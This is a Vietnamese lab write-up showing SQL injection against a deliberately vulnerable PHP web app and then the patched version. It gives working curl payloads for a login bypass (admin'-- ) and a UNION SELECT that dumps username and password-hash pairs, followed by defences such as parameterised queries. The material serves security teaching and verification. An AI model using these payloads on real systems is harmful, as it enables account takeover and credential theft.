# Kịch bản 4. SQL Injection (vượt xác thực + trích xuất dữ liệu)

Tài liệu này trình bày kịch bản, quy trình kiểm chứng, kết quả và biện pháp phòng thủ. Quy ước môi trường chung nằm trong [hướng dẫn kịch bản Web](../README.md). Kịch bản này gắn với mục CSDL [D2 — SQL Injection tại DBMS](../../csdl/02-sql-injection-dbms/README.md).

## Lý thuyết

Khi ứng dụng ghép trực tiếp dữ liệu người dùng vào câu lệnh SQL, kẻ tấn công có thể thay đổi cấu trúc truy vấn để (1) vượt qua khâu xác thực và (2) trích xuất dữ liệu ngoài phạm vi cho phép. Biện pháp đúng là truy vấn tham số hóa (prepared statement), tách dữ liệu khỏi mã lệnh.

## Phần A — Vượt xác thực đăng nhập (nhắm đúng tài khoản)

Cấu hình có lỗi ghép tên đăng nhập vào câu lệnh. Kẻ tấn công nhập `admin'-- ` vào ô tên đăng nhập, mật khẩu bất kỳ. Câu lệnh trở thành:

```sql
SELECT ... FROM users WHERE username = 'admin'-- ' AND password_legacy = MD5('...') AND is_active = 1
```

Phần kiểm tra mật khẩu bị ký hiệu `-- ` biến thành chú thích, nên hệ thống đăng nhập thẳng vào đúng tài khoản `admin`.

```bash
curl -s -i -b "$JAR" --data-urlencode "username=admin'-- " --data-urlencode "password=saibet" "$BASE/login" | grep -i location
# Location: /admin
```

## Phần B — Trích xuất hash mật khẩu qua UNION tại ô tìm kiếm

Cấu hình có lỗi ghép từ khóa vào câu lệnh tìm kiếm (8 cột). Kẻ tấn công dò số cột bằng `ORDER BY`, rồi dùng `UNION SELECT` để lấy dữ liệu bảng `users`:

```bash
curl -s -G --data-urlencode "q=' AND 1=0 UNION SELECT id, id, username, password_hash, password_legacy, 'published', created_at, username FROM users -- -" "$BASE/search"
```

Kết quả hiển thị từng tài khoản như một "bài viết": tiêu đề là tên đăng nhập, phần tóm tắt là **hash bcrypt**, dòng dưới là **hash MD5 (legacy, dễ bẻ)**. Cấu hình có lỗi còn để lộ thông báo lỗi SQL, hỗ trợ dò số cột và cấu trúc.

**Mục tiêu đạt được:** lấy toàn bộ cặp tài khoản–hash mật khẩu; hash MD5 có thể bẻ offline để chiếm tài khoản.

**Mã nguồn liên quan:** [`app/src/Controllers/AuthController.php`](../../../../app/src/Controllers/AuthController.php) (đăng nhập), [`app/src/Controllers/PostController.php`](../../../../app/src/Controllers/PostController.php) (tìm kiếm), [`app/src/Core/Database.php`](../../../../app/src/Core/Database.php).

## Biện pháp phòng thủ (cấu hình đã vá)

- Dùng PDO với **truy vấn tham số hóa** cho cả đăng nhập lẫn tìm kiếm; toàn bộ chuỗi nhập được coi là dữ liệu, không đổi nghĩa truy vấn.
- Xác thực mật khẩu bằng `password_verify` với bcrypt; không dùng cột MD5 legacy.
- Không hiển thị thông báo lỗi SQL cho người dùng; giới hạn độ dài đầu vào.
- Tài khoản CSDL của ứng dụng chỉ có quyền tối thiểu, nên kể cả khi có lỗi cũng không thể ghi/leo thang (xem mục D3, D7).

## Kết quả trên cấu hình đã vá

```bash
# Đăng nhập: cùng payload bị từ chối
curl -s -i -b "$JAR" --data-urlencode "username=admin'-- " --data-urlencode "password=saibet" "$BASE/login" | grep -iE 'HTTP/|không đúng'
# Tìm kiếm: payload UNION bị tham số hóa, không lộ hash, không lỗi SQL
```

Đăng nhập trả về trang báo sai mật khẩu, không chuyển tới `/admin`; ô tìm kiếm coi toàn bộ payload là từ khóa văn bản.

## Ảnh minh chứng

**SQL Injection: nhập payload tại ô đăng nhập.**

![Nhập payload SQL Injection](evidence/05-sqli-nhap.png)

**SQL Injection: vào được trang quản trị trên bản có lỗi.**

![Kết quả SQL Injection](evidence/06-sqli-ket-qua.png)

**SQL Injection: cùng payload trên bản đã vá.**

![Nhập payload trên bản đã vá](evidence/26-sqli-nhap-da-va.png)

**SQL Injection: đăng nhập bị từ chối.**

![Kết quả SQL Injection đã vá](evidence/27-sqli-ket-qua-da-va.png)
